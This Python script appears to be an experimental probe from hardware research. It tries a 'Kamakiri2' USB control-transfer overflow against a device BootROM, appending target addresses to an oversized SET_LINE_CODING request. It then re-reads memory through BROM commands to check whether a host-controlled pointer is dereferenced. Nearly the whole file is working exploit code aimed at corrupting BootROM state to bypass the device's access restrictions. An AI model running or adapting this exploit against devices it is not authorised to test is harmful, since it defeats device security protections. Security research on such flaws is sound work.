"""Probe 11 - Kamakiri2 pointer corruption, applied before any other CDC traffic.

p08/p09 applied the 8-byte SET_LINE_CODING first and wedged the CDC control
endpoint (GET_LINE_CODING then timed out), so the Kamakiri2 variant that reads
an over-long GET_LINE_CODING (bRequest 0x25, wLength 8) never got a chance to
run. Here the very first CDC traffic is the over-long GET_LINE_CODING, and the
corrupted address is tried first.

After the corruption, 0xDA mode 0 is re-tested: if the BROM now dereferences a
host-controlled pointer, a read that used to return 0x1D1A will return bytes.
Read-only - the overflow corrupts BROM state, it does not write flash.
"""
import struct
import sys
import time

from brom_usb import Log, Port, hx, release

log = Log("p11_kamakiri2")

P = None
DEV = None


def connect(max_wait=900):
    from brom_usb import handshake, wait_device
    import usb.util
    for attempt in range(1, max_wait):
        time.sleep(20.0)
        dev = wait_device(timeout=10, log=log)
        if dev is None:
            log(f"  device not present (attempt {attempt})")
            continue
        try:
            usb.util.claim_interface(dev, 1)
        except Exception:
            pass
        try:
            dev.ctrl_transfer(0x21, 0x20, 0, 0, bytes([0x00, 0x60, 0x24, 0x00, 0x00, 0x00, 0x08]), timeout=500)
            dev.ctrl_transfer(0x21, 0x22, 0x03, 0, b"", timeout=500)
        except Exception:
            pass
        if handshake(dev, log=log, tries=6):
            log(f"session up (attempt {attempt})")
            return Port(dev, log)
        log(f"  handshake refused (attempt {attempt})")
        release(dev)
    return None


def echo(data):
    if isinstance(data, int):
        data = bytes([data])
    P.write(data)
    back = P.read(len(data))
    if back != data:
        log(f"  echo mismatch sent={data.hex()} got={back.hex()}")
    return back == data


def da_read(addr, length=0x10):
    if not echo(0xDA):
        return None, b""
    echo(struct.pack(">I", 0))
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", length))
    st = P.read(2)
    if st == b"\x00\x00":
        data = b""
        t0 = time.time()
        while len(data) < length and time.time() - t0 < 4:
            data += P.read(length - len(data), timeout=1000)
        P.read(2)
        return st, data
    P.drain(200)
    return st, b""


def read32(addr, dwords=4):
    if not echo(0xD1):
        return None, b""
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", dwords))
    st = P.read(2)
    if st == b"\x00\x00":
        out = P.read(dwords * 4, timeout=2000)
        P.read(2)
        return st, out
    P.drain(200)
    return st, out


def show(tag, st, data):
    v = int.from_bytes(st, "big") if st and len(st) == 2 else None
    log(f"{tag:<44} status={st.hex() if st else None} ({hex(v) if v is not None else '?'})"
        f" data={hx(data, 48) if data else ''}")


P = connect()
if P is None:
    log("no BROM session")
    sys.exit(1)
DEV = P.dev

try:
    log("\n### baseline")
    for a in (0x0, 0x10000, 0x2000000):
        show(f"0xDA {a:#x}", *da_read(a))
    show("READ32 0x02000000", *read32(0x02000000))

    log("\n### FIRST CDC traffic: over-long GET_LINE_CODING (A1/25, wLength 8)")
    try:
        linecode = DEV.ctrl_transfer(0xA1, 0x25, 0, 0, 8, timeout=800)
        log(f"  GET_LINE_CODING(8) -> {hx(bytes(linecode), 32)}")
    except Exception as e:
        log(f"  over-long GET_LINE_CODING failed: {repr(e)}")
        linecode = None

    if linecode:
        for target in (0x02000000, 0x1000D000, 0x100A00, 0x02005E80):
            log(f"\n### kamakiri2 overflow with target {target:#x}")
            try:
                DEV.ctrl_transfer(0x21, 0x20, 0, 0,
                                  bytes(linecode) + struct.pack("<I", target), timeout=800)
            except Exception as e:
                log(f"  SET_LINE_CODING overflow: {repr(e)}")
            try:
                DEV.ctrl_transfer(0x80, 0x06, 0x02FF, 0, 9, timeout=800)
            except Exception as e:
                log(f"  GET_DESCRIPTOR: {repr(e)}")
            for a in (0x0, 0x40, 0x10000, 0x2000000):
                show(f"0xDA {a:#x} after overflow", *da_read(a))
            show(f"READ32 0x02000000 after overflow", *read32(0x02000000))
            alive = echo(0xFD) and len(P.read(4)) == 4
            log(f"  pipe alive: {alive}")
            if not alive:
                log("  pipe dead, stopping")
                break
except Exception as e:
    log("aborted:", repr(e))
finally:
    release(P.dev)
    log("log:", log.path)
